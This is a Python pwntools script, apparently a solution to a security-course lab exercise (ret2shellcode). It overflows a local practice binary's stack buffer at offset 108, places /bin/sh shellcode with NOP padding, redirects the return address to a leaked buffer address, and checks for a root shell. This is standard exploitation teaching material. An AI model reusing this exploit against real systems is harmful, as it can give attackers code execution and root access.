#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2shellcode —— 实验 2A 第 2 题
目标：栈可执行（NX 关闭），把自己的 shellcode 写进栈上的 buf / buf2，返回地址指过去。
运行：python3 ret2shellcode.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2shellcode'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

def main():
    p = process(TARGET)

    # 靶子先把 buf2 的地址打出来（真实题目中对应"信息泄漏"这一步）
    p.recvuntil(b'buf2 is at ')
    buf2 = int(p.recvline().strip(), 16)
    log.info('buf2 = %#x', buf2)
    p.recvuntil(b'challenge!\n')

    shellcode = asm(shellcraft.sh())
    log.info('shellcode (%d 字节): %s ...', len(shellcode), shellcode[:16].hex())
    assert len(shellcode) < OFFSET - 8

    # shellcode 放在 buf 开头（会被 strncpy 原样复制到 buf2），
    # 剩余空间用 nop 填充，最后把返回地址改成 buf2
    p.sendline(flat(shellcode.ljust(OFFSET, b'\x90'), p32(buf2)))

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2shellcode; id; echo DONE_ret2shellcode')
    out = p.recvuntil(b'DONE_ret2shellcode', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2shellcode 利用成功')

if __name__ == '__main__':
    main()
